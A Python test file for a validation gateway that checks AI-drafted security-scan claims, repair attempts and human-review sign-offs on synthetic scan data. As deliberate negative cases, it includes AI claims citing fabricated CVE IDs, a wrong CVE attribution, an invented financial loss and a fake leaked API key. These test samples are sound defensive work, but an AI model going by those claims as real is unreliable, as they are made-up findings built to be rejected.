"""
Phase 10 Tests for Golden Validation Dataset (Section 42), Bounded Repair Loop & Human Review
Foundations (Section 40), Safe Logging / Zero Secret Echo (Section 36), and ALL 15 Integrated
End-to-End Scenarios (Section 41, including 1,000-finding Large Scan & 4 Zero Findings states).

Uses Fake Provider / synthetic data ONLY (ZERO live Gemini API calls, ZERO DB/Redis/Celery/network).
"""

from __future__ import annotations

import unittest
from datetime import datetime, timezone
from typing import Dict, List, Sequence, Tuple

from core.ai_analysis import (
    AccessContext,
    AIAnalysisPayload,
    AnalysisInput,
    AnalysisOrchestrator,
    AnalysisTaskPlanner,
    BatchExecutionRecord,
    BatchExecutionState,
    BoundedRepairController,
    ClaimType,
    CollectedDraftClaimRecord,
    ComputedStatistics,
    ContractViolationError,
    CoverageManifest,
    CoverageStatus,
    CrossTenantViolationError,
    CVSSAssessmentRecord,
    DataAvailabilityState,
    DataLimitationRecord,
    DeepImmutableSnapshot,
    DeterministicSummaryService,
    DraftSecurityClaim,
    EnrichmentReference,
    EnrichmentVerificationStatus,
    EvidenceRecord,
    EvidenceRepresentationType,
    ExecutionStatus,
    FakeAIProvider,
    HumanReviewAuthorization,
    HumanReviewAuthorizationAuthority,
    HumanReviewController,
    HumanReviewDecisionRecord,
    InternalAssetRecord,
    InternalFindingRecord,
    KnowledgeGovernanceError,
    KnowledgeUsageMode,
    KnowledgeUsagePolicy,
    MAX_REPAIR_ATTEMPTS,
    PHASE_10_PRODUCTION_MODE_BLOCKED,
    ProjectKnowledgeLoader,
    PromptRegistry,
    ReferenceQualityFlags,
    RemediationCodeBlock,
    RepairRequestContract,
    SecurityKnowledgeLoader,
    SensitivityClass,
    SeverityCounts,
    SynthesisPlanner,
    ToolExecutionSummary,
    UncertaintyLevel,
    ValidationDecision,
    ValidationGateway,
    ValidationGatewayProtocol,
    ValidationReport,
    VerificationRequirement,
    VersionManifest,
    compute_claim_content_hash,
    compute_input_fingerprint,
    sha256_canonical,
)
from core.ai_analysis.context.contracts import BatchPlan, PlannedBatch, SynthesisPlanContract
from core.ai_analysis.prompts.registry import AnalysisTaskType
from tests.ai_analysis.golden_validation_dataset import (
    GOLDEN_DATASET_VERSION,
    build_golden_analysis_input,
    build_golden_validation_cases,
)
from tests.ai_analysis.test_phase10_gates_and_relational import build_synthetic_handoff_for_claims

_FIXED_TS = datetime(2026, 12, 9, 13, 0, 0, tzinfo=timezone.utc)


def _build_large_scan_input(num_findings: int = 1000) -> AnalysisInput:
    """Builds a synthetic large scan with `num_findings` findings across 10 assets & 1,000 evidence items."""
    versions = VersionManifest(
        project_kb_version="pkb-1.0.0",
        security_kb_version="skb-1.2.0",
        policy_version="validation-1.0.0",
        system_prompt_version="prompt-1.0.0",
        privacy_policy_version="privacy-1.0.0",
        redaction_policy_version="redaction-1.0.0",
    )
    assets = tuple(
        InternalAssetRecord(
            asset_id=f"asset-lg-{i:04d}",
            asset_alias=f"A_{i:04d}",
            asset_type="web_service",
            real_value=f"https://svc{i}.large-synth.invalid",
            pseudonymized_value=f"https://HOST_{i:03d}.example",
            scope_status="in_scope",
            is_api=False,
            open_ports=(443,),
            status_code=200,
            webserver="nginx/1.24.0",
            technologies=("nginx/1.24.0",),
        )
        for i in range(1, 11)
    )
    evidence_list: List[EvidenceRecord] = []
    findings_list: List[InternalFindingRecord] = []
    for i in range(1, num_findings + 1):
        a_idx = ((i - 1) % 10) + 1
        fid = f"find-lg-{i:04d}"
        f_alias = f"F_{i:04d}"
        eid = f"ev-lg-{i:04d}"
        e_alias = f"EV_{i:04d}"
        aid = f"asset-lg-{a_idx:04d}"
        a_alias = f"A_{a_idx:04d}"
        evidence_list.append(
            EvidenceRecord(
                evidence_id=eid,
                evidence_alias=e_alias,
                scan_id="scan-large-1000",
                finding_id=fid,
                asset_id=aid,
                evidence_source="nuclei",
                evidence_type="http_response",
                representation_type=EvidenceRepresentationType.EXCERPT,
                original_data_location=f"artifacts/scan-large-1000/f_{i:04d}.json",
                raw_excerpt_encrypted_ref=f"enc://scan-large-1000/ev-lg-{i:04d}",
                sanitized_pseudonymized_excerpt=f"Observed HTTP header check #{i} on HOST_{a_idx:03d}.example",
                collection_timestamp=_FIXED_TS,
                integrity_hash=f"{i:064x}",
                sensitivity_class=SensitivityClass.PSEUDONYMIZED,
                redaction_applied=True,
                pseudonymization_applied=True,
                excerpt_truncated=False,
            )
        )
        findings_list.append(
            InternalFindingRecord(
                finding_id=fid,
                finding_alias=f_alias,
                asset_id=aid,
                asset_alias=a_alias,
                finding_category="vulnerability",
                title_sanitized=f"Synthetic Security Header Finding #{i}",
                description_sanitized=f"Nuclei template matched header indicator #{i} on HOST_{a_idx:03d}.example.",
                source_tool="nuclei",
                source_rule="header-indicator",
                real_affected_url=f"https://svc{a_idx}.large-synth.invalid/item/{i}",
                pseudonymized_affected_url=f"https://HOST_{a_idx:03d}.example/item/{i}",
                scanner_severity="medium",
                effective_severity="medium",
                severity_source="scanner_default",
                verification_status="open",
                is_api_context=False,
                enrichment_ref_aliases=(),
                evidence_aliases=(e_alias,),
            )
        )

    stats = ComputedStatistics(
        statistics_scope="full_scan",
        vulnerability_count=num_findings,
        technology_detection_count=0,
        informational_count=0,
        unknown_severity_count=0,
        vulnerabilities_with_verified_cvss_count=0,
        vulnerabilities_without_verified_cvss_count=num_findings,
        vulnerabilities_with_stale_cvss_count=0,
        cvss_coverage_percentage=0.0,
        quarantined_test_count=0,
        total_observations=num_findings,
        severity_counts=SeverityCounts(
            critical=0, high=0, medium=num_findings, low=0, none=0, informational=0, unknown=0
        ),
    )
    tools = (
        ToolExecutionSummary(tool_name="httpx", status="success", duration_sec=4.0),
        ToolExecutionSummary(tool_name="nuclei", status="success", duration_sec=60.0),
    )
    fp = sha256_canonical({"scan_id": "scan-large-1000", "n": num_findings})
    return AnalysisInput(
        analysis_id="an-large-1000",
        owner_id=505,
        scan_id="scan-large-1000",
        target_domain_real="large-synth.invalid",
        target_domain_alias="TARGET_LARGE.example",
        scan_mode="sequential",
        scan_status="completed",
        origin_ip_availability=DataAvailabilityState.NOT_COLLECTED,
        assets=assets,
        findings=tuple(findings_list),
        enrichment_references=(),
        evidence_records=tuple(evidence_list),
        computed_statistics=stats,
        tool_executions=tools,
        knowledge_references=(),
        data_limitations=(),
        input_fingerprint=fp,
    )


def _build_zero_findings_input(
    *,
    scan_id: str,
    scan_status: str,
    tools: Tuple[ToolExecutionSummary, ...],
) -> AnalysisInput:
    versions = VersionManifest(
        project_kb_version="pkb-1.0.0",
        security_kb_version="skb-1.2.0",
        policy_version="validation-1.0.0",
        system_prompt_version="prompt-1.0.0",
        privacy_policy_version="privacy-1.0.0",
        redaction_policy_version="redaction-1.0.0",
    )
    assets = (
        InternalAssetRecord(
            asset_id="asset-zf-001",
            asset_alias="A_0001",
            asset_type="web_service",
            real_value="https://clean.zf-synth.invalid",
            pseudonymized_value="https://HOST_001.example",
            scope_status="in_scope",
            is_api=False,
            open_ports=(443,),
            status_code=200,
            webserver="nginx/1.24.0",
            technologies=("nginx/1.24.0",),
        ),
    )
    evidence = (
        EvidenceRecord(
            evidence_id="ev-zf-001",
            evidence_alias="EV_0001",
            scan_id=scan_id,
            finding_id=None,
            asset_id="asset-zf-001",
            evidence_source="httpx",
            evidence_type="tool_metadata",
            representation_type=EvidenceRepresentationType.EXCERPT,
            original_data_location=f"artifacts/{scan_id}/meta.json",
            raw_excerpt_encrypted_ref=f"enc://{scan_id}/ev-zf-001",
            sanitized_pseudonymized_excerpt="Observed web asset HOST_001.example; zero vulnerability matches recorded.",
            collection_timestamp=_FIXED_TS,
            integrity_hash=sha256_canonical(scan_id),
            sensitivity_class=SensitivityClass.PSEUDONYMIZED,
            redaction_applied=True,
            pseudonymization_applied=True,
            excerpt_truncated=False,
        ),
    )
    pkb_ref = build_golden_analysis_input().knowledge_references[0]
    stats = ComputedStatistics(
        statistics_scope="full_scan",
        vulnerability_count=0,
        technology_detection_count=0,
        informational_count=0,
        unknown_severity_count=0,
        vulnerabilities_with_verified_cvss_count=0,
        vulnerabilities_without_verified_cvss_count=0,
        vulnerabilities_with_stale_cvss_count=0,
        cvss_coverage_percentage=0.0,
        quarantined_test_count=0,
        total_observations=0,
        severity_counts=SeverityCounts(critical=0, high=0, medium=0, low=0, none=0, informational=0, unknown=0),
    )
    fp = sha256_canonical({"scan_id": scan_id, "status": scan_status, "tools": [t.model_dump() for t in tools]})
    return AnalysisInput(
        analysis_id=f"an-{scan_id}",
        owner_id=202,
        scan_id=scan_id,
        target_domain_real="zf-synth.invalid",
        target_domain_alias="TARGET_ZF.example",
        scan_mode="sequential",
        scan_status=scan_status,
        origin_ip_availability=DataAvailabilityState.NOT_COLLECTED,
        assets=assets,
        findings=(),
        enrichment_references=(),
        evidence_records=evidence,
        computed_statistics=stats,
        tool_executions=tools,
        knowledge_references=(pkb_ref,),
        data_limitations=(),
        input_fingerprint=fp,
    )


class TestPhase10GoldenValidationDataset(unittest.TestCase):
    """Section 42: Verifies ALL 15 Golden Validation Dataset cases against pre-specified ground truth."""

    def test_golden_validation_dataset_all_15_cases_match_ground_truth(self) -> None:
        self.assertEqual(GOLDEN_DATASET_VERSION, "golden-validation-2.0.0")
        inp = build_golden_analysis_input()
        cases = build_golden_validation_cases()
        self.assertEqual(len(cases), 15)
        gateway = ValidationGateway()

        for case in cases:
            with self.subTest(case_id=case.case_id, title=case.title):
                snap, access, bundle = build_synthetic_handoff_for_claims(inp, [case.claim])
                outcome = gateway.validate_handoff_detailed(bundle, snapshot=snap, access=access)
                self.assertEqual(len(outcome.analysis_output.claims), 1)
                sec_claim = outcome.analysis_output.claims[0]

                self.assertEqual(
                    sec_claim.claim_validation_status,
                    case.expected_decision,
                    f"{case.case_id}: expected {case.expected_decision}, got {sec_claim.claim_validation_status} "
                    f"(issues={[ (i.gate_id, i.violation_code) for i in outcome.validation_report.issues ]})",
                )
                self.assertEqual(sec_claim.claim_publishable, case.expected_claim_publishable)
                self.assertFalse(outcome.publication_eligibility.operational_production_publishable)

                actual_gates = {i.gate_id for i in outcome.validation_report.issues if i.claim_id == sec_claim.claim_id}
                actual_codes = {i.violation_code for i in outcome.validation_report.issues if i.claim_id == sec_claim.claim_id}
                for eg in case.expected_gate_ids:
                    self.assertIn(eg, actual_gates, f"{case.case_id}: missing expected gate {eg} in {actual_gates}")
                for ec in case.expected_violation_codes:
                    self.assertIn(ec, actual_codes, f"{case.case_id}: missing expected code {ec} in {actual_codes}")


class TestPhase10RepairLoopAndHumanReview(unittest.TestCase):
    """Section 40: ALL 13 Bounded Repair Loop & Human Review Foundations tests."""

    def setUp(self) -> None:
        self.inp = build_golden_analysis_input()
        self.gateway = ValidationGateway()

    def _bad_cve_claim(self) -> DraftSecurityClaim:
        return DraftSecurityClaim(
            draft_claim_key="bad_cve",
            claim_type=ClaimType.FINDING_ANALYSIS,
            subject_refs=("F_0001",),
            statement="Finding F_0001 matches fabricated CVE-2025-88888.",
            evidence_refs=("EV_0001",),
            enrichment_refs=("EREF_0001",),
            knowledge_refs=("SKB-INJ-SQLI-01",),
            uncertainty_level=UncertaintyLevel.MODERATE_UNCERTAINTY,
            verification_requirement=VerificationRequirement.ANALYST_REVIEW_RECOMMENDED,
            limitations=("Scanner status is open.",),
        )

    def _good_f1_claim(self, key: str = "fixed_f1") -> DraftSecurityClaim:
        return DraftSecurityClaim(
            draft_claim_key=key,
            claim_type=ClaimType.FINDING_ANALYSIS,
            subject_refs=("F_0001",),
            statement="Finding F_0001 SQL syntax error indicator matches authoritative CVE-2023-34362 (CWE-89, CVSS v3.1 9.8 from nvd@nist.gov).",
            evidence_refs=("EV_0001",),
            enrichment_refs=("EREF_0001",),
            knowledge_refs=("SKB-INJ-SQLI-01",),
            uncertainty_level=UncertaintyLevel.MODERATE_UNCERTAINTY,
            verification_requirement=VerificationRequirement.ANALYST_REVIEW_RECOMMENDED,
            limitations=("Scanner status is open; manual verification required.",),
        )

    def test_repair_succeeds_attempt_1_and_attempt_2_and_exhausts_after_2(self) -> None:
        snap, access, bundle = build_synthetic_handoff_for_claims(self.inp, [self._bad_cve_claim()])

        # 1) Succeeds on attempt 1
        out1 = ValidationGateway().validate_handoff_detailed(
            bundle, snapshot=snap, access=access, repair_callback=lambda req: (self._good_f1_claim(),)
        )
        self.assertEqual(len(out1.repair_sessions), 1)
        self.assertEqual(out1.repair_sessions[0].attempts_used, 1)
        self.assertTrue(out1.repair_sessions[0].attempts[0].succeeded)
        self.assertEqual(out1.analysis_output.claims[0].claim_validation_status, ValidationDecision.ACCEPTED)

        # 2) Succeeds on attempt 2 (attempt 1 still bad, attempt 2 fixed)
        def _fix_on_2(req: RepairRequestContract) -> Tuple[DraftSecurityClaim, ...]:
            if req.attempt_number == 1:
                return (self._bad_cve_claim(),)
            return (self._good_f1_claim(),)

        out2 = ValidationGateway().validate_handoff_detailed(
            bundle, snapshot=snap, access=access, repair_callback=_fix_on_2
        )
        self.assertEqual(out2.repair_sessions[0].attempts_used, 2)
        self.assertFalse(out2.repair_sessions[0].attempts[0].succeeded)
        self.assertTrue(out2.repair_sessions[0].attempts[1].succeeded)
        self.assertEqual(out2.analysis_output.claims[0].claim_validation_status, ValidationDecision.ACCEPTED)

        # 3) Violation persists after 2 attempts -> REJECTED + REPAIR_ATTEMPTS_EXHAUSTED
        out3 = ValidationGateway().validate_handoff_detailed(
            bundle, snapshot=snap, access=access, repair_callback=lambda req: (self._bad_cve_claim(),)
        )
        self.assertEqual(out3.repair_sessions[0].attempts_used, MAX_REPAIR_ATTEMPTS)
        self.assertEqual(out3.repair_sessions[0].repair_blocked_reason, "REPAIR_ATTEMPTS_EXHAUSTED")
        self.assertEqual(out3.validation_report.overall_decision, ValidationDecision.REJECTED)
        self.assertEqual(out3.analysis_output.execution_metadata.status, ExecutionStatus.REJECTED)

    def test_repair_new_violation_counter_non_resettable_critical_block_and_dropped_subject(self) -> None:
        snap, access, bundle = build_synthetic_handoff_for_claims(self.inp, [self._bad_cve_claim()])

        # 4) Repair introduces a NEW violation (financial fabrication) -> tracked in new_violation_codes_introduced!
        def _introduce_new_err(req: RepairRequestContract) -> Tuple[DraftSecurityClaim, ...]:
            return (
                self._good_f1_claim().model_copy(
                    update={"statement": "F_0001 SQL indicator matches CVE-2023-34362 and causes $9 million financial loss."}
                ),
            )

        out_new = ValidationGateway().validate_handoff_detailed(
            bundle, snapshot=snap, access=access, repair_callback=_introduce_new_err
        )
        self.assertIn("TARGET_PROPERTY_FABRICATION", out_new.repair_sessions[0].attempts[0].new_violation_codes_introduced)
        self.assertEqual(out_new.validation_report.overall_decision, ValidationDecision.REJECTED)

        # 5) Attempt to bypass non-resettable repair counter (reusing same BoundedRepairController) -> 0 more attempts!
        shared_ctrl = BoundedRepairController()
        gw_shared = ValidationGateway(repair_controller=shared_ctrl)
        gw_shared.validate_handoff_detailed(bundle, snapshot=snap, access=access, repair_callback=lambda r: (self._bad_cve_claim(),))
        self.assertEqual(shared_ctrl.get_attempts_used(analysis_id=self.inp.analysis_id, batch_id="batch_0001"), 2)
        second_call = gw_shared.validate_handoff_detailed(bundle, snapshot=snap, access=access, repair_callback=lambda r: (self._good_f1_claim(),))
        self.assertEqual(second_call.repair_sessions[0].repair_blocked_reason, "REPAIR_ATTEMPT_LIMIT_EXCEEDED")
        self.assertEqual(len(second_call.repair_sessions[0].attempts), 0)

        # 6) Critical security violation (cross-tenant / secret leak) -> 0 AI repair attempts!
        callback_invoked = False

        def _should_never_run(req: RepairRequestContract):
            nonlocal callback_invoked
            callback_invoked = True
            return (self._good_f1_claim(),)

        secret_claim = self._good_f1_claim().model_copy(
            update={"statement": "Leaked secret AIzaSyD-NeverSendToRepair123456789012345 on F_0001."}
        )
        snap_s, acc_s, bundle_s = build_synthetic_handoff_for_claims(self.inp, [secret_claim])
        out_sec = ValidationGateway().validate_handoff_detailed(
            bundle_s, snapshot=snap_s, access=acc_s, repair_callback=_should_never_run
        )
        self.assertFalse(callback_invoked, "AI repair callback MUST NEVER be invoked for a secret leak!")
        self.assertEqual(out_sec.repair_sessions[0].attempts_used, 0)
        self.assertIn("NON_REPAIRABLE_SECURITY_VIOLATION", out_sec.repair_sessions[0].repair_blocked_reason or "")
        # Zero secret echo in repr / report!
        self.assertNotIn("NeverSendToRepair", repr(out_sec.validation_report))

        # 7) Attempt to drop required subject during repair -> caught with DROPPED_REQUIRED_SUBJECT_IN_REPAIR!
        out_drop = ValidationGateway().validate_handoff_detailed(
            bundle, snapshot=snap, access=access, repair_callback=lambda req: ()
        )
        self.assertIn("F_0001", out_drop.repair_sessions[0].attempts[0].dropped_required_subjects)
        self.assertEqual(out_drop.validation_report.overall_decision, ValidationDecision.REJECTED)

    def test_human_review_foundations_all_security_controls(self) -> None:
        code_claim = DraftSecurityClaim(
            draft_claim_key="rem_code",
            claim_type=ClaimType.REMEDIATION_RECOMMENDATION,
            subject_refs=("F_0001",),
            statement="Apply parameterized query mitigation per SKB-INJ-SQLI-01 for CWE-89.",
            evidence_refs=("EV_0001",),
            enrichment_refs=("EREF_0001",),
            knowledge_refs=("SKB-INJ-SQLI-01",),
            uncertainty_level=UncertaintyLevel.MODERATE_UNCERTAINTY,
            verification_requirement=VerificationRequirement.MANUAL_VERIFICATION_REQUIRED,
            limitations=("Requires staging verification.",),
            code_blocks=(
                RemediationCodeBlock(
                    language="python",
                    snippet="cursor.execute('SELECT id FROM t WHERE q=%s', (q,))",
                    verification_note="Verify schema names.",
                ),
            ),
        )
        companion_f1 = DraftSecurityClaim(
            draft_claim_key="hr_f1",
            claim_type=ClaimType.FINDING_ANALYSIS,
            subject_refs=("F_0001",),
            statement="Nuclei observed a SQL syntax error indicator on HOST_001.example matching CWE-89 (CVE-2023-34362).",
            evidence_refs=("EV_0001",),
            enrichment_refs=("EREF_0001",),
            knowledge_refs=("SKB-INJ-SQLI-01",),
            uncertainty_level=UncertaintyLevel.MODERATE_UNCERTAINTY,
            verification_requirement=VerificationRequirement.ANALYST_REVIEW_RECOMMENDED,
            limitations=("Scanner status is open.",),
        )
        companion_f2 = DraftSecurityClaim(
            draft_claim_key="hr_f2",
            claim_type=ClaimType.FINDING_ANALYSIS,
            subject_refs=("F_0002",),
            statement="Wapiti observed HTTP 500 on HOST_002.example/v1/orders mapped to CWE-209 and API8:2023 (no CVE assigned).",
            evidence_refs=("EV_0002",),
            enrichment_refs=("EREF_0002",),
            uncertainty_level=UncertaintyLevel.MODERATE_UNCERTAINTY,
            verification_requirement=VerificationRequirement.ANALYST_REVIEW_RECOMMENDED,
            limitations=("Reference EREF_0002 is stale.",),
        )
        companion_f3 = DraftSecurityClaim(
            draft_claim_key="hr_f3",
            claim_type=ClaimType.FINDING_ANALYSIS,
            subject_refs=("F_0003",),
            statement="httpx observed nginx/1.24.0 banner on HOST_001.example.",
            evidence_refs=("EV_0003",),
            uncertainty_level=UncertaintyLevel.MODERATE_UNCERTAINTY,
            verification_requirement=VerificationRequirement.ANALYST_REVIEW_RECOMMENDED,
            limitations=("Evidence EV_0003 is truncated.",),
        )
        snap, access, bundle = build_synthetic_handoff_for_claims(
            self.inp, [code_claim, companion_f1, companion_f2, companion_f3]
        )
        outcome = self.gateway.validate_handoff_detailed(bundle, snapshot=snap, access=access)
        sec_claim = outcome.analysis_output.claims[0]
        self.assertEqual(sec_claim.claim_validation_status, ValidationDecision.REVIEW_REQUIRED)
        self.assertFalse(sec_claim.claim_publishable)
        self.assertEqual(outcome.validation_report.overall_decision, ValidationDecision.REVIEW_REQUIRED)
        self.assertEqual(outcome.analysis_output.execution_metadata.status, ExecutionStatus.VALIDATING)

        ev_digest = sha256_canonical([e.model_dump(mode="json") for e in self.inp.evidence_records])
        claim_hash = compute_claim_content_hash(sec_claim)

        # 8) Automated agent or SKB sign-off token rejected structurally!
        with self.assertRaises(Exception):
            HumanReviewAuthorization(
                reviewer_id="bot-01",
                reviewer_role="security_analyst",
                authorized_owner_id=access.owner_id,
                authorized_scan_id=access.scan_id,
                authorized_analysis_id=self.inp.analysis_id,
                authorization_token_id="tok-12345678",
                is_automated_agent=True,  # type: ignore[arg-type]
                issued_at=_FIXED_TS,
                authorization_proof="0" * 64,
            )

        # 9) Unauthorized reviewer (wrong owner_id, even if signed for owner 999) rejected!
        bad_auth = HumanReviewAuthorizationAuthority.issue_authorization(
            reviewer_id="analyst-evil",
            reviewer_role="security_analyst",
            authorized_owner_id=999,
            authorized_scan_id=access.scan_id,
            authorized_analysis_id=self.inp.analysis_id,
            authorization_token_id="tok-evil-1234",
            issued_at=_FIXED_TS,
        )
        bad_rec = HumanReviewDecisionRecord(
            review_id="REV-001",
            analysis_id=self.inp.analysis_id,
            claim_id=sec_claim.claim_id,
            owner_id=999,
            scan_id=access.scan_id,
            claim_content_hash=claim_hash,
            evidence_context_digest=ev_digest,
            reviewed_violation_codes=("REMEDIATION_CODE_REVIEW_REQUIRED",),
            reviewer_authorization=bad_auth,
            review_decision="approved_after_review",
            review_rationale="Unauthorized reviewer attempt.",
            reviewed_at=_FIXED_TS,
            versions=bundle.execution_metadata.versions,
        )
        with self.assertRaises(CrossTenantViolationError):
            self.gateway.apply_human_review_decisions(
                outcome=outcome, bundle=bundle, snapshot=snap, access=access, review_records=[bad_rec]
            )

        # 10) Review targeting a DIFFERENT claim_id rejected!
        good_auth = HumanReviewAuthorizationAuthority.issue_authorization(
            reviewer_id="analyst-01",
            reviewer_role="senior_security_engineer",
            authorized_owner_id=access.owner_id,
            authorized_scan_id=access.scan_id,
            authorized_analysis_id=self.inp.analysis_id,
            authorization_token_id="tok-valid-9999",
            issued_at=_FIXED_TS,
        )
        wrong_cid_rec = bad_rec.model_copy(
            update={"owner_id": access.owner_id, "claim_id": "CLM-B999-9999", "reviewer_authorization": good_auth}
        )
        with self.assertRaises(ContractViolationError):
            self.gateway.apply_human_review_decisions(
                outcome=outcome, bundle=bundle, snapshot=snap, access=access, review_records=[wrong_cid_rec]
            )

        # 11) Claim content modified after review -> claim_content_hash mismatch invalidates review!
        stale_hash_rec = bad_rec.model_copy(
            update={
                "owner_id": access.owner_id,
                "claim_content_hash": "f" * 64,
                "reviewer_authorization": good_auth,
            }
        )
        with self.assertRaises(ContractViolationError):
            self.gateway.apply_human_review_decisions(
                outcome=outcome, bundle=bundle, snapshot=snap, access=access, review_records=[stale_hash_rec]
            )

        # 12) Valid scoped human review approves REVIEW_REQUIRED claim (operational production stays BLOCKED!)
        valid_rec = bad_rec.model_copy(
            update={
                "owner_id": access.owner_id,
                "claim_content_hash": claim_hash,
                "reviewer_authorization": good_auth,
                "review_rationale": "Verified parameterized SQL snippet safely mitigates CWE-89 for staging review.",
            }
        )
        reviewed_out = self.gateway.apply_human_review_decisions(
            outcome=outcome, bundle=bundle, snapshot=snap, access=access, review_records=[valid_rec]
        )
        self.assertEqual(reviewed_out.analysis_output.claims[0].claim_validation_status, ValidationDecision.ACCEPTED)
        self.assertFalse(reviewed_out.publication_eligibility.operational_production_publishable)

        # 13) Attempt to override cross-tenant REJECTED violation via human review MUST fail!
        xtenant_claim = code_claim.model_copy(update={"subject_refs": ("F_9999",)})
        snap_x, acc_x, bundle_x = build_synthetic_handoff_for_claims(self.inp, [xtenant_claim])
        out_x = self.gateway.validate_handoff_detailed(bundle_x, snapshot=snap_x, access=acc_x)
        x_claim = out_x.analysis_output.claims[0]
        override_rec = valid_rec.model_copy(
            update={"claim_id": x_claim.claim_id, "claim_content_hash": compute_claim_content_hash(x_claim)}
        )
        with self.assertRaises(ContractViolationError):
            self.gateway.apply_human_review_decisions(
                outcome=out_x, bundle=bundle_x, snapshot=snap_x, access=acc_x, review_records=[override_rec]
            )


class TestPhase10All15IntegratedScenarios(unittest.TestCase):
    """Section 41: ALL 15 Integrated End-to-End Scenarios (incl. 1,000-finding Large Scan & 4 Zero Findings states)."""

    def setUp(self) -> None:
        self.inp = build_golden_analysis_input()
        self.gateway = ValidationGateway()
        self.assertIsInstance(self.gateway, ValidationGatewayProtocol)

    def _valid_full_golden_claims(self) -> Tuple[DraftSecurityClaim, ...]:
        return (
            DraftSecurityClaim(
                draft_claim_key="c_f1",
                claim_type=ClaimType.FINDING_ANALYSIS,
                subject_refs=("F_0001",),
                statement="Nuclei observed a SQL error indicator on HOST_001.example matching CWE-89 (CVE-2023-34362, CVSS v3.1 9.8 from nvd@nist.gov).",
                evidence_refs=("EV_0001",),
                enrichment_refs=("EREF_0001",),
                knowledge_refs=("SKB-INJ-SQLI-01",),
                uncertainty_level=UncertaintyLevel.MODERATE_UNCERTAINTY,
                verification_requirement=VerificationRequirement.ANALYST_REVIEW_RECOMMENDED,
                limitations=("Scanner result is open.",),
            ),
            DraftSecurityClaim(
                draft_claim_key="c_f2",
                claim_type=ClaimType.FINDING_ANALYSIS,
                subject_refs=("F_0002",),
                statement="Wapiti observed HTTP 500 on HOST_002.example/v1/orders mapped to CWE-209 and API8:2023 (no CVE assigned); this does not prove SQL injection.",
                evidence_refs=("EV_0002",),
                enrichment_refs=("EREF_0002",),
                uncertainty_level=UncertaintyLevel.MODERATE_UNCERTAINTY,
                verification_requirement=VerificationRequirement.ANALYST_REVIEW_RECOMMENDED,
                limitations=("Reference EREF_0002 is stale and open.",),
            ),
            DraftSecurityClaim(
                draft_claim_key="c_f3",
                claim_type=ClaimType.FINDING_ANALYSIS,
                subject_refs=("F_0003",),
                statement="httpx observed nginx/1.24.0 server banner on HOST_001.example; banner alone does not prove a vulnerability.",
                evidence_refs=("EV_0003",),
                uncertainty_level=UncertaintyLevel.MODERATE_UNCERTAINTY,
                verification_requirement=VerificationRequirement.ANALYST_REVIEW_RECOMMENDED,
                limitations=("Evidence excerpt EV_0003 is truncated.",),
            ),
            DraftSecurityClaim(
                draft_claim_key="c_a3",
                claim_type=ClaimType.ASSET_ANALYSIS,
                subject_refs=("A_0003",),
                statement="Asset A_0003 is a third-party Cloudflare CDN edge endpoint on port 443; insufficient internal evidence to assess origin configuration.",
                evidence_refs=(),
                uncertainty_level=UncertaintyLevel.INSUFFICIENT_EVIDENCE,
                verification_requirement=VerificationRequirement.ANALYST_REVIEW_RECOMMENDED,
                limitations=("Third-party CDN edge asset with no direct origin evidence.",),
                missing_evidence_to_confirm=("Authorized origin server scan evidence.",),
            ),
        )

    def test_scenario_01_valid_multi_batch_and_synthesis_with_production_blocked(self) -> None:
        snap, access, bundle = build_synthetic_handoff_for_claims(self.inp, self._valid_full_golden_claims())
        batch_out = self.gateway.validate_handoff_detailed(bundle, snapshot=snap, access=access)
        self.assertEqual(batch_out.validation_report.overall_decision, ValidationDecision.ACCEPTED_WITH_WARNINGS)
        self.assertTrue(batch_out.obligation_coverage.all_obligations_satisfied)

        valid_synth = DraftSecurityClaim(
            draft_claim_key="synth_01",
            claim_type=ClaimType.SECURITY_POSTURE_ASSESSMENT,
            subject_refs=("scan_scope",),
            statement="Across the full scan, 2 vulnerabilities and 1 technology detection were observed across 3 assets with CVSS coverage 50.0%.",
            uncertainty_level=UncertaintyLevel.MODERATE_UNCERTAINTY,
            verification_requirement=VerificationRequirement.ANALYST_REVIEW_RECOMMENDED,
            limitations=("kiterunner was skipped; one enrichment reference is stale; business criticality is NOT_COLLECTED.",),
        )
        readiness, final_out = self.gateway.validate_final_synthesis(
            batch_outcome=batch_out,
            bundle=bundle,
            snapshot=snap,
            access=access,
            synthesis_draft_claims=[valid_synth],
        )
        self.assertTrue(readiness.is_synthesis_allowed)
        self.assertEqual(final_out.analysis_output.coverage_details.coverage_status, CoverageStatus.COMPLETE)
        self.assertTrue(final_out.publication_eligibility.logical_validation_eligible)
        self.assertFalse(final_out.publication_eligibility.operational_production_publishable)
        self.assertTrue(PHASE_10_PRODUCTION_MODE_BLOCKED)

    def test_scenario_02_03_04_hallucinated_ref_wrong_attribution_and_insufficient_evidence(self) -> None:
        # Scenario 2 — Hallucinated reference
        c_fab = self._valid_full_golden_claims()[0].model_copy(
            update={"statement": "F_0001 matches fabricated CVE-2026-77777."}
        )
        s2, a2, b2 = build_synthetic_handoff_for_claims(self.inp, [c_fab])
        o2 = self.gateway.validate_handoff_detailed(b2, snapshot=s2, access=a2)
        self.assertEqual(o2.validation_report.overall_decision, ValidationDecision.REJECTED)
        self.assertFalse(o2.publication_eligibility.logical_validation_eligible)

        # Scenario 3 — Wrong relational attribution
        c_rel = self._valid_full_golden_claims()[1].model_copy(
            update={"statement": "F_0002 HTTP 500 corresponds to CVE-2023-34362."}
        )
        s3, a3, b3 = build_synthetic_handoff_for_claims(self.inp, [c_rel])
        o3 = self.gateway.validate_handoff_detailed(b3, snapshot=s3, access=a3)
        self.assertEqual(o3.validation_report.overall_decision, ValidationDecision.REJECTED)
        self.assertIn("CVE_ATTRIBUTION_MISMATCH", [i.violation_code for i in o3.validation_report.issues])

        # Scenario 4 — Honest insufficient_evidence accepted without confirming vulnerability
        c_ins = DraftSecurityClaim(
            draft_claim_key="ins_ok",
            claim_type=ClaimType.FINDING_ANALYSIS,
            subject_refs=("F_0002",),
            statement="Available evidence EV_0002 is insufficient to confirm whether F_0002 is exploitable.",
            evidence_refs=("EV_0002",),
            uncertainty_level=UncertaintyLevel.INSUFFICIENT_EVIDENCE,
            verification_requirement=VerificationRequirement.MANUAL_VERIFICATION_REQUIRED,
            limitations=("Only HTTP 500 status observed; reference EREF_0002 is stale.",),
            missing_evidence_to_confirm=("Application error logs.",),
        )
        s4, a4, b4 = build_synthetic_handoff_for_claims(self.inp, [c_ins])
        o4 = self.gateway.validate_handoff_detailed(b4, snapshot=s4, access=a4)
        self.assertIn(
            o4.analysis_output.claims[0].claim_validation_status,
            (ValidationDecision.ACCEPTED, ValidationDecision.ACCEPTED_WITH_WARNINGS),
        )

